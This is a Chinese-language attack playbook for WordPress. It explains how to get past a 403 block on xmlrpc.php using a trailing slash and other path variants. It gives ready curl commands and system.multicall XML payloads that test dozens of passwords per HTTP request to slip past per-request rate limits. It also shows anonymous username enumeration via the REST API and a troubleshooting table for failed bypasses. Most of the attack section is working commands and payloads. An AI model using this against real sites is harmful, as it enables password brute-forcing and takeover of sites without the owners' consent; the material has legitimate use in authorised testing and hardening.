# WordPress XML-RPC 被 403 硬封禁 → 末尾斜杠绕过（恢复 multicall 爆破面）

## 适用面 / 前置
- 目标是 WordPress（`/wp-login.php` 200、`/wp-json/` 有 `namespaces`、页面资源带 `ver=x.y.z`）
- **`POST /xmlrpc.php` 返回 403，且是「拒绝页」而不是 404/405**：
  本例 LiteSpeed 返回 787B 的 `Access to this resource on the server is denied!`，body 里没有 `<methodResponse>`
- 成因：主机面板（cPanel/LiteSpeed 的 XML-RPC 保护开关）、`.htaccess` 的 `<Files "xmlrpc.php">`、
  或安全插件按**字面文件名**做 deny。这类规则不覆盖带 PATH_INFO 的 `/xmlrpc.php/`
- 零凭据：不需要账号 / Cookie / nonce

> 判型要点：403 + 固定小体积 HTML = 规则层拦截（可以试着绕）；
> 404/405 = 端点真的被禁用或不存在（换 wp-login.php 单发，别在这上面耗）。

## 1) 基线：证明是「被规则拦」
```bash
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H 'Content-Type: text/xml' \
  --data '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>' \
  'https://<HOST>/xmlrpc.php'
# 期望：403 787
```

## 2) 绕过：同一请求体，路径末尾加斜杠
```bash
curl -s --noproxy '*' -H 'Content-Type: text/xml' \
  --data '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>' \
  'https://<HOST>/xmlrpc.php/' | head -c 400
# 期望：HTTP 200，body 形如
# <?xml version="1.0"?><methodResponse><params><param><value><array><data>
#   <value><string>system.multicall</string></value>
#   <value><string>pingback.ping</string></value>
#   <value><string>wp.getUsersBlogs</string></value> ...
```
判据：`grep -o 'system.multicall\|pingback.ping\|wp.getUsersBlogs'` 至少命中 multicall + getUsersBlogs，
返回体是完整方法表（本例 4272B / 80+ 方法）。

其它可一并试的变体（同一规则常一起漏）：
`/xmlrpc.php//`、`//xmlrpc.php`、`/xmlrpc.php/.`、`/xmlrpc.php%2f`、
`/xmlrpc.php?x=1`（query 一般不绕 `Files` 规则，但值得一发）。
注意 nginx `location ~* xmlrpc\.php` 这类正则同样不匹配尾斜杠。

## 3) 证明 multicall 真执行（不是只列了方法名）
```xml
<?xml version="1.0"?>
<methodCall><methodName>system.multicall</methodName><params><param><value><array><data>
  <value><struct>
    <member><name>methodName</name><value><string>demo.sayHello</string></value></member>
    <member><name>params</name><value><array><data></data></array></value></member>
  </struct></value>
  <value><struct>
    <member><name>methodName</name><value><string>demo.addTwoNumbers</string></value></member>
    <member><name>params</name><value><array><data>
      <value><int>2</int></value><value><int>3</int></value>
    </data></array></value></member>
  </struct></value>
</data></array></value></param></params></methodCall>
```
期望 200 且依次出现 `<string>Hello!</string>` 与 `<int>5</int>`。

## 4) 单请求批量试口令（放大点）
```xml
<?xml version="1.0"?>
<methodCall><methodName>system.multicall</methodName><params><param><value><array><data>
  <value><struct>
    <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
    <member><name>params</name><value><array><data>
      <value><string><USER_1></string></value><value><string><PW_1></string></value>
    </data></array></value></member>
  </struct></value>
  <!-- ... 重复到数十条 ... -->
</data></array></value></param></params></methodCall>
```
- 每条独立返回：错口令 → `faultCode 403` + `Nome de usuário ou senha incorretos.`（英文环境为
  `Incorrect username or password.`）；单条 403 只说明该组凭据错，**不影响后续条目**
- 成功判据：该条目返回含 `<name>blogName</name>`（或 WP 4.4+ 的 `wp.getUsersBlogs` 正常 struct）
- 关键观察：一次 HTTP 200 里包含 N 次凭据校验 → 按「请求数」计的限速/WAF 计数被绕开
- 实测 12 组一次性塞入，12 条全部各自返回 faultCode 403，证明每条都进了真实校验逻辑（非缓存/非假响应）

## 5) 配套：用户名匿名可得
```bash
curl -s --noproxy '*' 'https://<HOST>/wp-json/wp/v2/users?per_page=100'
# 200，数组里 id + slug；slug 即 XML-RPC 登录名
# REST 被关时：GET /?author=1 → 301 Location: /author/<slug>/
```
本例枚举出 7 个账号（id=1 为首个管理员），站点无登录锁定、无验证码 → 撞开风险显著上升。

## 失败常见原因
| 现象 | 原因 / 处理 |
|---|---|
| `/xmlrpc.php/` 仍 403 | 规则是正则/前缀而非字面文件名；再试 `/xmlrpc.php//`、`//xmlrpc.php`、`/xmlrpc.php%2f` |
| `/xmlrpc.php/` 404 | Web 服务器开了 `AcceptPathInfo Off` / 或该路径被重写；改用 `/xmlrpc.php?` 或走 wp-login.php |
| `/xmlrpc.php/` 200 但 body 是首页 HTML | 站点做了 SPA/伪静态回落，不是 XML-RPC；换个已知存在的 PHP 文件确认 PATH_INFO 是否被支持 |
| 200 但方法表里没有 `system.multicall` | 插件（如 disable-xmlrpc）只留部分方法；放弃批量，退回单发 |
| multicall 返回 `faultCode 405` / `multicall not allowed` | 服务端显式禁用 multicall，逐条单发 |
| 全部 faultCode 403 但怀疑是 WAF 假响应 | 先用 `demo.sayHello` 拿 `Hello!` 做阳性对照，再判断 |

## 定级
单看是「加固规则被绕过」，本身不给权限 → 单独按 low/medium。
但与匿名用户枚举 + multicall + 无锁定/无验证码叠加后，等于把在线口令爆破的成本压到极低
（N 组凭据/请求，且不动用被计数的那条路径），实战按 medium 处理；一旦命中弱口令即整站接管。